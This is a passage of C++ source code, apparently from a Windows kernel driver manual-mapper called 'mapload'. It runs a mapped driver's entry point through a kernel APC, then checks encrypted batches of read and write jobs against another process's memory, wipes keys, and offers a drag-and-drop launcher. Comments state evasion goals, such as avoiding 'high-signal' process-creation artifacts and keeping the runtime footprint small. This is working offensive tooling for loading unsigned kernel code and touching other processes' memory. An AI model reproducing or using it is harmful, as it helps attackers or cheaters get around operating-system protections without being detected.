    if (jobConfigVa && apcThunkRva && apcKernelStub)
    {
        // No KfCallAddr thread/event/wait. The KAPC normal routine runs
        // DriverEntry at PASSIVE_LEVEL in the loader's own thread.
        ok = mapload::runner::CallEntryApc(apcKernelStub, base + apcThunkRva,
                                           arg2, g_NtoskrnlBase, &status, nullptr,
                                           &jobEntryConfig);
    }
    else
    {
        // Non-job/canary payloads keep the generic entry shot.
        ok = mapload::runner::CallEntry(base, entryRva, arg2, &status);
    }
#endif

    // PostboxApcEntry copies the loader stack config/API block to its kernel
    // stack entry block and zeroes the user block before DriverEntry. Wipe the
    // loader image and re-zero the reserved staging block so no stale keys
    // survive a pre-entry or driver-side copy failure.
    if (jobRequested && jobBuffer.View && jobEntryBlockVa)
    {
        SecureZeroMemory(
            static_cast<uint8_t*>(jobBuffer.View) + PostboxJobEntryBlockOffset,
            sizeof(JobConfigPageImage));
    }
    if (jobRequested)
        SecureZeroMemory(&jobConfigImage, sizeof(jobConfigImage));

    // If entry did not complete successfully, DriverEntry may have failed
    // before its own config/API wipe. Clear the view anchor prefix and the
    // KAPC/status regions in the view page while the view is still mapped,
    // then unmap the view (which discards the private page).
    if (jobRequested && !ok && allocBase && jobConfigVa)
    {
        (void)WipeViewConfig(jobConfigVa);
    }

    // The entry is quiescent. One kmap pass unmaps the system image view (which
    // also discards the private config/KAPC/status page) before result
    // verification. If this fails, kmap keeps its state and ShutdownProvider
    // retries the remaining teardown.
    if (jobRequested && allocBase)
    {
        bool ImageReleased = false;
        const bool TeardownOk = kmap::ShutdownPool(&ImageReleased);
        if (ImageReleased)
            MAPLOAD_LOGF("[+] job: image view released");
        else
            MAPLOAD_LOGF("[-] job: image view release failed");
        if (TeardownOk)
        {
            allocBase = 0;
            allocSize = 0;
            jobConfigVa = 0;
            jobEntryBlockVa = 0;
        }
    }

    // Job-only results: the driver sealed the result records back into the
    // section. Open the batch and the read/write regions before trusting any
    // status.
    if (jobRequested && !ok)
    {
        // A failed entry has no sealed result. Do not interpret the
        // uninitialized section as a batch; the image view has already been
        // released.
        LogJobVerificationFailed();
        pb::WipePostboxKeys(&jobKeys);
    }
    else if (jobRequested)
    {
        auto* ResultView = static_cast<uint8_t*>(jobBuffer.View);
        PostboxJobBatch Results{};
        memcpy(&Results, ResultView, sizeof(Results));

        // ResultMac is a plaintext trailer over the sealed body; verify it
        // before decrypting or trusting any field.
        const uint64_t ResultMac = Results.ResultMac;
        Results.ResultMac = 0;
        bool JobVerify = pb::JobResultMac(jobKeys, Results) == ResultMac;
        if (JobVerify)
        {
            JobVerify = pb::JobCryptBatch(&Results, jobKeys, jobNonce, true);
            JobVerify = JobVerify &&
                        Results.Magic == RuntimeJobBatchMagic() &&
                        Results.Version == PostboxJobBatchVersion &&
                        Results.Flags == 0 &&
                        Results.Reserved == RuntimeJobDoneMagic() &&
                        Results.Count == jobExpectedCount &&
                        Results.Count <= PostboxJobMax &&
                        Results.TargetPid == (jobSelf ? 0ull : static_cast<uint64_t>(jobPid)) &&
                        Results.TargetCreateTime == (jobSelf ? 0ull : jobCreateTime) &&
                        Results.Nonce == jobNonce;
        }

        // Verify and open each sealed data region only after the result batch
        // authenticated and validated. Write regions retain the request SipKey0
        // MAC; result read regions carry a SipKey1 MAC.
        if (JobVerify)
        {
            auto DataMacOk = [&](uint32_t index, uint32_t op,
                                 uint64_t dataOff, const uint8_t key[16]) -> bool
            {
                if (index >= Results.Count) return false;
                pb::SipHashState MacState{};
                if (!pb::JobDataMacInit(&MacState, key, jobNonce,
                                        index, op, jobSize))
                    return false;
                for (uint32_t Off = 0; Off < jobSize; Off += 0x400)
                {
                    uint32_t N = jobSize - Off;
                    if (N > 0x400) N = 0x400;
                    pb::JobDataMacUpdate(&MacState,
                                         ResultView + dataOff + Off, N);
                }
                const uint64_t ComputedMac = pb::JobDataMacFinish(&MacState);
                return ComputedMac == Results.Jobs[index].Reserved;
            };

            if (jobRead && jobReadIndex != 0xFFFFFFFFu)
            {
                if (!DataMacOk(jobReadIndex, pb_job_read, jobDataRead,
                               jobKeys.SipKey1) ||
                    !pb::JobCryptData(ResultView + jobDataRead, jobSize,
                                      jobKeys, jobNonce, jobReadIndex,
                                      pb_job_read, 0))
                    JobVerify = false;
            }
            if (JobVerify && jobWrite && jobWriteIndex != 0xFFFFFFFFu)
            {
                if (!DataMacOk(jobWriteIndex, pb_job_write, jobDataWrite,
                               jobKeys.SipKey0) ||
                    !pb::JobCryptData(ResultView + jobDataWrite, jobSize,
                                      jobKeys, jobNonce, jobWriteIndex,
                                      pb_job_write, 0))
                    JobVerify = false;
            }
        }

        if (JobVerify)
        {
            for (uint32_t i = 0; i < Results.Count && i < PostboxJobMax; ++i)
            {
                const PostboxJobRecord& R = Results.Jobs[i];
                MAPLOAD_LOGF("[*] job[%u] op %u status 0x%08X done %u/%u",
                    i, R.Op, R.Status, R.Done, R.Size);
                if (R.Status != 0 || R.Done != R.Size)
                    JobVerify = false;
            }
        }

        if (JobVerify && jobRead && jobWrite)
        {
            const auto* ReadBack = ResultView + jobDataRead;
            const auto* WriteSource = ResultView + jobDataWrite;
            if (memcmp(ReadBack, WriteSource, jobSize) != 0)
                JobVerify = false;
            if (jobSelf && memcmp(jobTestBuffer.P, WriteSource, jobSize) != 0)
                JobVerify = false;
        }

        if (JobVerify)
            MAPLOAD_LOGF("[+] job: batch verified (%u jobs)", Results.Count);
        else
            LogJobVerificationFailed();

        ok = ok && JobVerify;
        pb::WipePostboxKeys(&jobKeys);
        SecureZeroMemory(&Results, sizeof(Results));
    }

#ifndef MAPLOAD_JOB_ONLY
    if (canaryMode)
    {
        uint64_t observed = 0;
        const bool readOk = DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(canaryVa)),
                                          &observed, sizeof(observed)) != FALSE;
        const bool canaryOk = readOk && observed == 0x1122334455667788ull;

        if (!readOk)
            MAPLOAD_LOGF("[-] canary: readback failed at 0x%llX", (unsigned long long)canaryVa);
        else if (canaryOk)
            MAPLOAD_LOGF("[+] canary: observed 0x%016llX", (unsigned long long)observed);
        else
            MAPLOAD_LOGF("[-] canary: mismatch 0x%016llX (expected 0x1122334455667788)",
                (unsigned long long)observed);

        KfHeapFree(canaryPage);
        ok = ok && canaryOk;
    }

    if (kfReady) KfUninit();
#endif
    ShutdownProvider();
    jobInstanceGuard.Close();

#ifndef MAPLOAD_JOB_ONLY
    g_entryConfirmed = ok;
#endif

    if (ok)
        MAPLOAD_LOGF("[+] done - entry returned success (status 0x%08llX)",
                     (unsigned long long)status);
    else
        MAPLOAD_LOGF("[-] done - entry failed or never confirmed (status 0x%08llX)",
                     (unsigned long long)status);
    return ok ? 0 : 1;
}

// ---------------------------------------------------------------------------
// Drag-and-drop front door.
//
// Explorer passes the dropped file as argv[1]. A bare existing path is treated
// as the payload. The loader must already be elevated because it needs
// SeLoadDriverPrivilege; the console stays open with a single verdict line
// instead of vanishing as soon as the run finishes.
// ---------------------------------------------------------------------------
#ifdef MAPLOAD_JOB_ONLY
int main(int argc, char** argv)
{
    int watchRc = 0;
    if (TryRunPrearmWatchChild(&watchRc))
        return watchRc;
    const int rc = mapload_main(argc, argv);
    // Disable the loader's enabled privileges before returning.
    mapload::RestorePrivileges();
    MiniReleaseSyscalls();
    return rc;
}
#else
int main(int argc, char** argv)
{
    int watchRc = 0;
    if (TryRunPrearmWatchChild(&watchRc))
        return watchRc;
    const bool dropped =
        argc >= 2 &&
        argv[1][0] != '-' &&
        inh::GetFileAttributesA(argv[1]) != INVALID_FILE_ATTRIBUTES;

    if (dropped && !IsElevated())
    {
        // Do not relaunch elevated: a second loader process is a high-signal
        // process-creation artifact. Require an elevated start instead.
        LogSetQuiet(false);
        MAPLOAD_LOGF("[!] administrator rights are required for SeLoadDriverPrivilege.");
        MAPLOAD_LOGF("press Enter to close...");
        (void)getchar();
        return 1;
    }

    const int rc = mapload_main(argc, argv);

    // Disable the loader's enabled privileges before returning. The token dies
    // with the process, but this keeps the runtime footprint consistent.
    mapload::RestorePrivileges();

    if (dropped)
    {
        LogSetQuiet(false);
        if (rc == 0 && g_entryConfirmed)
            MAPLOAD_LOGF("RESULT: DRIVER MAPPED; ENTRY RETURNED SUCCESS");
        else if (rc == 0)
            MAPLOAD_LOGF("RESULT: COMMAND SUCCEEDED; NO ENTRY CONFIRMATION");
        else
            MAPLOAD_LOGF("RESULT: MAPPING OR ENTRY FAILED (exit %d)", rc);
        MAPLOAD_LOGF("press Enter to close...");
        (void)getchar();
    }

    MiniReleaseSyscalls();
    return rc;
}
#endif
